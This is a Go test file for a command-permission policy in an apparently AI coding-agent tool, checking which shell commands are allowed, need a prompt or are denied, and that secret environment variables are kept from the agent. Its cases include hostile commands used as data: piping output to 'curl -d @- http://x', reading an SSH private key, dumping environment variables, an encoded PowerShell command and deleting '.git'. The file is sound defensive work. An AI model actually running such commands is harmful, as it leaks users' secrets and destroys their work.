package hands_test

import (
	"os"
	"strings"
	"testing"

	"tealprint/internal/hands"
)

func TestDecide(t *testing.T) {
	root := `C:\work\game`
	home := `C:\Users\me\AppData\Roaming\TealPrint`
	std := hands.Settings{Level: hands.Standard, Root: root, Home: home}
	cases := []struct {
		cmd      string
		level    string
		decision string
		class    string
	}{
		// Reading and building are free at the standard level.
		{"git status", "", hands.Allow, hands.ClassRead},
		{"git diff -- src", "", hands.Allow, hands.ClassRead},
		{"dir src", "", hands.Allow, hands.ClassRead},
		{"go test ./...", "", hands.Allow, hands.ClassBuild},
		{"go test ./... 2>&1", "", hands.Allow, hands.ClassBuild},
		{"npm run build && npm test", "", hands.Allow, hands.ClassBuild},
		{"dotnet format", "", hands.Allow, hands.ClassBuild},
		{`go build -o C:\work\game\bin\app.exe .`, "", hands.Allow, hands.ClassBuild},
		{"echo ok > out.txt", "", hands.Allow, hands.ClassBuild},
		// Strict asks for everything but reading.
		{"go test ./...", hands.Strict, hands.Ask, hands.ClassBuild},
		{"git status", hands.Strict, hands.Allow, hands.ClassRead},
		// Packages ask unless trusted.
		{"npm install left-pad", "", hands.Ask, hands.ClassPackage},
		{"pip install requests", "", hands.Ask, hands.ClassPackage},
		{"npm install left-pad", hands.Trusted, hands.Allow, hands.ClassPackage},
		// The network and unknown commands ask.
		{"curl https://example.com", "", hands.Ask, hands.ClassNetwork},
		{"go test ./... | curl -d @- http://x", "", hands.Ask, hands.ClassNetwork},
		{"mytool --fix", "", hands.Ask, hands.ClassUnknown},
		{"powershell -Command Get-Date", "", hands.Ask, hands.ClassUnknown},
		{"taskkill /IM node.exe", "", hands.Ask, hands.ClassSystem},
		// Never: Git history, TealPrint's data, secrets, outside paths, system admin, hidden scripts.
		{"git commit -am wip", "", hands.Deny, hands.ClassGitWrite},
		{"git reset --hard HEAD~3", "", hands.Deny, hands.ClassGitWrite},
		{"go test ./... && git push", "", hands.Deny, hands.ClassGitWrite},
		{`type C:\Users\me\AppData\Roaming\TealPrint\llm.json`, "", hands.Deny, hands.ClassForbidden},
		{`dir %APPDATA%\TealPrint`, "", hands.Deny, hands.ClassForbidden},
		{"echo %TEALPRINT_USER_TOKEN%", "", hands.Deny, hands.ClassForbidden},
		{"set", "", hands.Deny, hands.ClassForbidden},
		{"Get-ChildItem env:", "", hands.Deny, hands.ClassForbidden},
		{"powershell -EncodedCommand ZQBjAGgAbwA=", "", hands.Deny, hands.ClassForbidden},
		{`del C:\Windows\temp\x`, "", hands.Deny, hands.ClassOutside},
		{`copy secrets.txt ..\elsewhere`, "", hands.Deny, hands.ClassOutside},
		{`type ~\.ssh\id_rsa`, "", hands.Deny, hands.ClassOutside},
		{"schtasks /create /tn x /tr y", "", hands.Deny, hands.ClassSystem},
		{"rmdir /s /q .git", "", hands.Deny, hands.ClassGitWrite},
		{`mklink /J door C:\elsewhere`, "", hands.Deny, hands.ClassSystem},
		{"mklink /J door src", "", hands.Deny, hands.ClassSystem},
		{"New-Item -ItemType Junction -Path door -Target src", "", hands.Deny, hands.ClassSystem},
		{"", "", hands.Deny, hands.ClassUnknown},
	}
	for _, c := range cases {
		s := std
		if c.level != "" {
			s.Level = c.level
		}
		v := hands.Decide(c.cmd, s)
		if v.Decision != c.decision || v.Class != c.class {
			t.Errorf("%q (%s) = %s/%s (%s), want %s/%s", c.cmd, s.Level, v.Decision, v.Class, v.Reason, c.decision, c.class)
		}
	}

	// A command the user allowed stops asking, but never overrides a forbidden rule.
	s := std
	s.Allowed = []string{"mytool --fix", "git push"}
	if v := hands.Decide("mytool --fix", s); v.Decision != hands.Allow {
		t.Errorf("allowed command = %+v", v)
	}
	if v := hands.Decide("git push", s); v.Decision != hands.Deny {
		t.Errorf("an allowed entry relaxed a forbidden rule: %+v", v)
	}
}

func TestEnvHasNoSecrets(t *testing.T) {
	t.Setenv("TEALPRINT_USER_TOKEN", "abc")
	t.Setenv("ANTHROPIC_API_KEY", "sk")
	t.Setenv("MY_SERVICE_TOKEN", "x")
	t.Setenv("DB_PASSWORD", "x")
	t.Setenv("TEALPRINT_TEST_KEEP", "")
	for _, kv := range hands.Env() {
		name, _, _ := strings.Cut(kv, "=")
		for _, bad := range []string{"TEALPRINT_USER_TOKEN", "ANTHROPIC_API_KEY", "MY_SERVICE_TOKEN", "DB_PASSWORD"} {
			if name == bad {
				t.Errorf("%s reached the agent's commands", name)
			}
		}
	}
	if os.Getenv("PATH") != "" {
		found := false
		for _, kv := range hands.Env() {
			found = found || strings.HasPrefix(strings.ToUpper(kv), "PATH=")
		}
		if !found {
			t.Error("PATH was removed")
		}
	}
}
